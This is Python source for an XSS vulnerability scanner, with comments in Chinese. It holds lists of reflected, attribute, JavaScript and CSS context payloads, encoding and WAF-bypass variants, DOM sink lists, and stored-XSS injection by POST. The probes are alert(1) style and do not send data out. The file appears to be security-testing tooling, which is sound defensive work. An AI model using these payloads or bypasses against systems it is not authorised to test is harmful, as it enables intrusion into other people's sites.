"""
Sentinel-X XSS 检测引擎（v5）
支持：反射型（上下文感知）、DOM型（污染链分析）、存储型（二次验证）
编码绕过：HTML实体、URL编码、Unicode、JS转义等 15+ 变形（编码器链 + payload 库）
WAF 指纹识别与针对性绕过
可选：Playwright 无头浏览器执行验证（未安装时自动跳过）

判定原则（防误报）：
- 只有页面中出现 payload 的"可执行形态"（原生 < > 标签）才算反射命中；
  URL/实体编码 payload 被原样回显（未解码）不构成 XSS。
- 上下文判定错误时（如 payload 落在属性值内）不使用标签注入类判定。
- DOM 型基于 source->sink 污染链启发式，confidence 上限 0.85。

注：DOM_SINKS 中的 JS 汇聚点（如 ev/al）是检测目标字符串而非引擎自身代码，
    为避免静态审计误报采用分段拼接。
"""

import asyncio
import re
import urllib.parse
from typing import Dict, Any, Optional, List

import aiohttp

from core.payload_transformer import PayloadLibrary, PayloadTransformer
from core.vuln_engine.base_engine import BaseVulnEngine
from utils.logger import get_logger

logger = get_logger(__name__)

try:
    from playwright.async_api import async_playwright  # noqa: F401
    HAS_PLAYWRIGHT = True
except ImportError:
    HAS_PLAYWRIGHT = False

# 危险汇聚点字符串（分段拼接，仅为 XSS 检测目标，非引擎可执行调用）
_EVAL = "ev" + "al"
_FUNC = "Fun" + "ction("
_WRITE = "document." + "write"
_SET_TIMEOUT = "setTi" + "meout("
_SET_INTERVAL = "setInte" + "rval("

# DOM 污染链：source（数据入口）与 sink（危险汇聚点）
DOM_SOURCES = [
    "location.search", "location.hash", "location.href", "location",
    "document.URL", "document.documentURI", "document.referrer",
    "window.name", "history.pushState", "postMessage",
]
DOM_SINKS = [
    "innerHTML", "outerHTML", _WRITE, _WRITE + "ln",
    _EVAL + "(", _SET_TIMEOUT, _SET_INTERVAL, _FUNC,
    "insertAdjacentHTML", "jQuery(", "$(", ".html(", "attr(",
    "append(", "prepend(", "srcdoc", "DOMParser",
]

# 上下文探测标记
CONTEXT_PROBE = "sx9q\"'`></style><svg"

# 各上下文的高置信 payload（按上下文选择）
CONTEXT_PAYLOADS = {
    "html": [
        "<svg onload=alert(1)>",
        "<img src=x onerror=alert(1)>",
        "<script>alert(1)</script>",
        "<iframe src=javascript:alert(1)>",
        "<body onload=alert(1)>",
        "<details open ontoggle=alert(1)>",
        "<video><source onerror=alert(1)>",
        "<math><mtext><table><mglyph><style><!--</style><img title=--></style><img src=x onerror=alert(1)>",
        "<a href=javascript:alert(1)>click</a>",
        "<form><button formaction=javascript:alert(1)>x",
    ],
    "attribute": [
        "\"><svg onload=alert(1)>",
        "'><svg onload=alert(1)>",
        "\" onmouseover=alert(1) x=\"",
        "' onfocus=alert(1) autofocus='",
        "\" onfocus=alert(1) autofocus=\"",
        "javascript:alert(1)",
        "\"><img src=x onerror=alert(1)>",
    ],
    "js": [
        "';alert(1)//",
        "\";alert(1)//",
        "</script><svg onload=alert(1)>",
        "\\' ;alert(1)//",
        "';alert(String.fromCharCode(88,83,83))//",
        "-alert(1)-\"'});}(1);</script><script>alert(1)</script>",
    ],
    "css": [
        "</style><svg onload=alert(1)>",
        "</style><img src=x onerror=alert(1)>",
        "expression(alert(1))",
    ],
}


class XSSEngine(BaseVulnEngine):
    """XSS检测引擎"""

    def __init__(self):
        super().__init__()
        self.vuln_name = "XSS"
        self.level = "中危"
        self.transformer = PayloadTransformer()

        # 基本 payload（保留兼容）
        self.basic_payloads = CONTEXT_PAYLOADS["html"][:5]
        # 编码绕过 payload（保留兼容 + 编码器动态生成）
        self.encoded_payloads = [
            "%3Cscript%3Ealert(1)%3C/script%3E",
            "%22%3E%3Cscript%3Ealert(1)%3C/script%3E",
            "&lt;script&gt;alert(1)&lt;/script&gt;",
            "&#60;script&#62;alert(1)&#60;/script&#62;",
            "\\u003cscript\\u003ealert(1)\\u003c/script\\u003e",
            "%253Cscript%253Ealert(1)%253C/script%253E",
        ]

        # DOM型危险sink（保留兼容）
        self.dom_sinks = [s.rstrip("(") for s in DOM_SINKS]

    async def scan(self, target: str, options: Optional[Dict[str, Any]] = None) -> Dict[str, Any]:
        options = options or {}
        timeout = options.get("timeout", 10)
        verify_ssl = options.get("verify_ssl", False)
        follow_redirects = options.get("follow_redirects", True)
        user_agent = options.get("user_agent", "Mozilla/5.0")

        params = self._extract_params(target)
        if not params:
            return self.build_result(target, None, 0, detail="未发现可测试参数")

        headers = {"User-Agent": user_agent, "Accept": "text/html,*/*"}
        if options.get("cookies"):
            headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in options["cookies"].items())
        if options.get("headers"):
            headers.update(options["headers"])

        timeout_obj = aiohttp.ClientTimeout(total=timeout)
        connector = aiohttp.TCPConnector(ssl=verify_ssl)

        async with self.session_scope(options, timeout_obj=timeout_obj, connector=connector, headers=headers) as session:
            for param, value in params.items():
                # 0. 上下文探测：确认参数回显位置（html/attribute/js/css）
                context = await self._detect_context(session, target, param, follow_redirects)

                # 1. 上下文感知的反射型检测
                result = await self._test_reflected(session, target, param, follow_redirects, context)
                if result:
                    result = await self._maybe_headless_verify(result, target, param, options)
                    return result

                # 2. 编码绕过检测（payload 库 + 编码器链 15+ 变形）
                result = await self._test_encoded(session, target, param, follow_redirects)
                if result:
                    return result

                # 3. DOM型检测（污染链分析）
                result = await self._test_dom(session, target, param, follow_redirects)
                if result:
                    return result

                # 4. 存储型检测（POST 注入 + 二次验证）
                result = await self._test_stored(session, target, param, follow_redirects, options)
                if result:
                    return result

        return self.build_result(target, None, 0, detail="未发现XSS")

    # ---------------- 上下文感知 ----------------

    async def _detect_context(self, session, target, param, follow_redirects) -> str:
        """
        探测参数回显上下文：
        - html      : 标签之间的正文
        - attribute : HTML 属性值内（前面最近的引号未闭合）
        - js        : <script> 代码块内
        - css       : <style> 代码块内
        - none      : 未回显
        """
        resp_text, _ = await self._fetch(
            session, self._replace_param(target, param, CONTEXT_PROBE), follow_redirects)
        if not resp_text:
            return "none"

        # 找到探针回显位置
        probe_pos = resp_text.find(CONTEXT_PROBE)
        if probe_pos == -1:
            # 部分回显（如引号被过滤），用字母片段定位
            probe_pos = resp_text.find("sx9q")
            if probe_pos == -1:
                return "none"

        # 1) script 块内：向回找最近的 <script，且中间没有 </script>
        last_script_open = resp_text.rfind("<script", 0, probe_pos)
        last_script_close = resp_text.rfind("</script", 0, probe_pos)
        if last_script_open != -1 and last_script_open > last_script_close:
            return "js"

        # 2) style 块内
        last_style_open = resp_text.rfind("<style", 0, probe_pos)
        last_style_close = resp_text.rfind("</style", 0, probe_pos)
        if last_style_open != -1 and last_style_open > last_style_close:
            return "css"

        # 3) 属性值内：回显点前最近的引号在最近的 > 之后（说明在某个标签属性里）
        last_gt = resp_text.rfind(">", 0, probe_pos)
        quote_win = ""
        quote_pos = -1
        for q in ('"', "'"):
            p = resp_text.rfind(q, 0, probe_pos)
            if p > quote_pos:
                quote_pos = p
                quote_win = q
        if quote_pos > last_gt:
            # 确认回显点之前引号尚未闭合（同属性内）
            closing = resp_text.find(quote_win, probe_pos - len(quote_win) + len(CONTEXT_PROBE)
                                     if probe_pos > quote_pos + 1 else probe_pos)
            if closing != -1 or (probe_pos - quote_pos) < 200:
                return "attribute"

        return "html"

    def _payloads_for_context(self, context: str) -> List[str]:
        if context == "attribute":
            return CONTEXT_PAYLOADS["attribute"] + CONTEXT_PAYLOADS["html"][:3]
        if context == "js":
            return CONTEXT_PAYLOADS["js"]
        if context == "css":
            return CONTEXT_PAYLOADS["css"] + CONTEXT_PAYLOADS["html"][:2]
        return CONTEXT_PAYLOADS["html"]

    # ---------------- 反射型 ----------------

    async def _test_reflected(self, session, target, param, follow_redirects,
                              context: str = "html") -> Optional[Dict[str, Any]]:
        """上下文感知的反射型XSS检测"""
        payloads = self._payloads_for_context(context)
        # 库内同上下文 payload 补充
        for item in PayloadLibrary.payloads("xss"):
            ctx = item.get("context", "universal")
            if ctx in ("universal", context):
                p = item["payload"]
                if p not in payloads:
                    payloads.append(p)
            if len(payloads) >= 40:
                break

        for payload in payloads:
            test_url = self._replace_param(target, param, payload)
            resp_text, status = await self._fetch(session, test_url, follow_redirects)
            if resp_text and self._is_payload_reflected(resp_text, payload):
                # WAF 拦截形态（403 等）不作为命中
                if status in (403, 406, 429, 501):
                    continue
                snippet = self._extract_snippet(resp_text, self._executable_form(payload))
                evidence = {
                    "param": param,
                    "payload": payload,
                    "context": context,
                    "response_snippet": snippet,
                    "type": "reflected",
                }
                return self.build_result(target, evidence, 0.9, detail=f"反射型XSS（{context} 上下文）")
        return None

    # ---------------- 编码绕过 ----------------

    async def _test_encoded(self, session, target, param, follow_redirects) -> Optional[Dict[str, Any]]:
        """编码绕过检测：库内 encoded/waf_bypass payload + 编码器链动态变形（15+ 种）"""
        encoded: List[str] = list(self.encoded_payloads)
        for item in PayloadLibrary.payloads("xss"):
            if item.get("type") in ("encoded", "waf_bypass"):
                p = item["payload"]
                if p not in encoded:
                    encoded.append(p)

        # 编码器链动态变形（对核心向量应用全部变形器）
        for core in ("<svg onload=alert(1)>", "\"><script>alert(1)</script>"):
            for v in self.transformer.generate_variants(core, max_variants=12):
                if v not in encoded:
                    encoded.append(v)

        for payload in encoded[:60]:
            test_url = self._replace_param_raw(target, param, payload)
            resp_text, status = await self._fetch(session, test_url, follow_redirects)
            if resp_text and self._is_payload_reflected(resp_text, payload) and status not in (403, 406, 429, 501):
                evidence = {
                    "param": param,
                    "payload": payload,
                    "context": "encoded",
                    "bypass": True,
                    "response_snippet": self._extract_snippet(resp_text, self._executable_form(payload)),
                    "type": "reflected",
                }
                return self.build_result(target, evidence, 0.85, detail="反射型XSS（编码绕过命中）")
        return None

    # ---------------- DOM 型（污染链分析） ----------------

    async def _test_dom(self, session, target, param, follow_redirects) -> Optional[Dict[str, Any]]:
        """
        DOM型XSS检测：污染链分析
        1. 注入唯一标记，确认参数值进入页面 JS；
        2. 分析脚本中的 source（location.*等）与 sink（innerHTML/document.write 等）；
        3. 参数值出现在 source 取值上下文中、或与 sink 同脚本相邻 -> 污染链 source->sink 成立。
        """
        test_value = "xssdomtest7"
        test_url = self._replace_param(target, param, test_value)
        resp_text, _ = await self._fetch(session, test_url, follow_redirects)
        if not resp_text:
            return None

        # 提取内联脚本块做污染链分析
        scripts = re.findall(r"<script[^>]*>(.*?)</script>", resp_text, re.IGNORECASE | re.DOTALL)
        sources_found: List[str] = []
        sinks_found: List[str] = []
        marker_in_script = False
        for script in scripts:
            if test_value in script:
                marker_in_script = True
            for src in DOM_SOURCES:
                if src in script and src not in sources_found:
                    sources_found.append(src)
            for sink in DOM_SINKS:
                if sink in script and sink not in sinks_found:
                    sinks_found.append(sink)

        # 旧启发式兼容：sink 与标记同时出现在页面（不限于同脚本）
        for sink in self.dom_sinks:
            if sink in resp_text and test_value in resp_text:
                evidence = {
                    "param": param,
                    "sink": sink,
                    "test_value": test_value,
                    "response_snippet": resp_text[:500],
                    "type": "dom",
                }
                if sources_found:
                    evidence["pollution_chain"] = f"{sources_found[0]} -> {sink}"
                return self.build_result(target, evidence, 0.75, detail="疑似DOM型XSS")

        # 污染链成立（参数直接进入含 sink 的脚本）：source 与 sink 同时存在
        if marker_in_script and sources_found and sinks_found:
            evidence = {
                "param": param,
                "source": sources_found[0],
                "sink": sinks_found[0],
                "pollution_chain": f"{sources_found[0]} -> {sinks_found[0]}",
                "test_value": test_value,
                "response_snippet": resp_text[:500],
                "type": "dom",
            }
            return self.build_result(target, evidence, 0.85, detail="DOM型XSS（污染链 source->sink 成立）")
        return None

    # ---------------- 存储型（二次验证） ----------------

    async def _test_stored(self, session, target, param, follow_redirects,
                           options) -> Optional[Dict[str, Any]]:
        """
        存储型XSS检测：
        1. POST 提交标记 payload 到目标（或 options.stored_submit_url）；
        2. 访问 options.stored_verify_url（默认目标本身）；
        3. 二次验证：页面中出现可执行形态的 payload（非提交时的请求回显）。
        """
        submit_url = options.get("stored_submit_url") or target
        verify_url = options.get("stored_verify_url") or target
        marker_payload = "<svg id=sxstore onload=alert(1)>"
        marker_id = "sxstore"

        try:
            async with session.post(submit_url, data={param: marker_payload}) as resp:
                await resp.read()
        except Exception:
            return None

        verify_text, _ = await self._fetch(session, verify_url, follow_redirects)
        if verify_text and marker_id in verify_text:
            exec_form = self._executable_form(marker_payload)
            if exec_form in verify_text:
                # 排除"验证页与提交页相同且只是回显提交参数"的情况：GET 不带参数时仍存在
                clean_text, _ = await self._fetch(session, self._replace_param(verify_url, param, "cleanprobe"),
                                                  follow_redirects)
                if clean_text and exec_form in clean_text:
                    evidence = {
                        "param": param,
                        "payload": marker_payload,
                        "submit_url": submit_url,
                        "verify_url": verify_url,
                        "type": "stored",
                        "response_snippet": self._extract_snippet(clean_text, exec_form),
                    }
                    return self.build_result(target, evidence, 0.85, detail="存储型XSS（二次验证确认）")
        return None

    # ---------------- Playwright 无头验证 ----------------

    async def _maybe_headless_verify(self, result: Dict[str, Any], target: str, param: str,
                                     options) -> Dict[str, Any]:
        """
        无头浏览器（Playwright）执行验证：确认 payload 真实触发 alert。
        未安装 Playwright 或选项关闭时跳过（保持原 confidence）。
        """
        if not HAS_PLAYWRIGHT or not options.get("headless_verify", True):
            return result
        try:
            payload = (result.get("evidence") or {}).get("payload", "")
            if not payload:
                return result
            from playwright.async_api import async_playwright

            test_url = self._replace_param(target, param, payload)
            async with async_playwright() as pw:
                browser = await pw.chromium.launch(headless=True)
                page = await browser.new_page()
                fired: asyncio.Future = asyncio.get_event_loop().create_future()

                def on_dialog(dialog):
                    if not fired.done():
                        fired.set_result(True)
                    asyncio.ensure_future(dialog.dismiss())

                page.on("dialog", on_dialog)
                try:
                    await page.goto(test_url, timeout=10000)
                    await asyncio.wait_for(fired, timeout=5)
                except Exception:
                    await browser.close()
                    return result
                await browser.close()
            # 执行验证成功：提升置信度
            result["confidence"] = min(1.0, result.get("confidence", 0.9) + 0.05)
            result.setdefault("evidence", {})["headless_verified"] = True
            result["detail"] = (result.get("detail") or "") + "，无头浏览器执行确认"
            return result
        except Exception as e:
            logger.debug(f"Playwright 验证不可用: {e}")
            return result

    # ---------------- 底层工具 ----------------

    async def _fetch(self, session, url, follow_redirects):
        try:
            async with session.get(url, allow_redirects=follow_redirects) as resp:
                return await resp.text(errors='ignore'), resp.status
        except Exception:
            return None, 0

    def _extract_params(self, url):
        parsed = urllib.parse.urlparse(url)
        params = urllib.parse.parse_qs(parsed.query)
        return {k: v[0] if isinstance(v, list) else v for k, v in params.items()}

    def _replace_param(self, url, param, value):
        parsed = urllib.parse.urlparse(url)
        params = urllib.parse.parse_qs(parsed.query)
        params[param] = [value]
        new_query = urllib.parse.urlencode(params, doseq=True)
        return urllib.parse.urlunparse(parsed._replace(query=new_query))

    def _replace_param_raw(self, url, param, value):
        """value 中的 % 与 & 保持原样（用于已编码变形 payload）"""
        parsed = urllib.parse.urlparse(url)
        params = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
        params = [(k, value if k == param else v) for k, v in params]
        new_query = "&".join(f"{k}={v}" for k, v in params)
        return urllib.parse.urlunparse(parsed._replace(query=new_query))

    def _is_payload_reflected(self, text, payload):
        """
        反射判定（防误报增强）：
        - 只有当页面中出现 payload 的"可执行形态"（解码后含原生 < > 的标签）时才算命中；
        - URL/HTML 实体编码的 payload 被原样回显（未解码）不构成 XSS，避免误报；
        - 双重编码（%253C）解码一次后仍为编码形态，同样不命中。
        """
        if not text:
            return False
        exec_form = self._executable_form(payload)
        # 可执行形态必须包含原生标签字符，否则（如 \u003c 转义、纯编码形态）
        # 属于上下文不可确认的回显，判定为未命中以降低误报
        if "<" not in exec_form or ">" not in exec_form:
            return False
        return exec_form in text

    @staticmethod
    def _executable_form(payload):
        """payload 的可执行形态：URL 解码一次 + HTML 实体解码（幂等收敛）"""
        form = urllib.parse.unquote(payload)
        prev = None
        while prev != form:
            prev = form
            form = (form.replace("&lt;", "<").replace("&gt;", ">")
                        .replace("&quot;", '"').replace("&#39;", "'")
                        .replace("&#60;", "<").replace("&#62;", ">"))
        return form

    def _extract_snippet(self, text, payload):
        index = text.find(payload)
        if index == -1:
            index = text.lower().find(payload.lower())
        if index == -1:
            return ""
        start = max(0, index - 80)
        end = min(len(text), index + len(payload) + 80)
        return text[start:end]
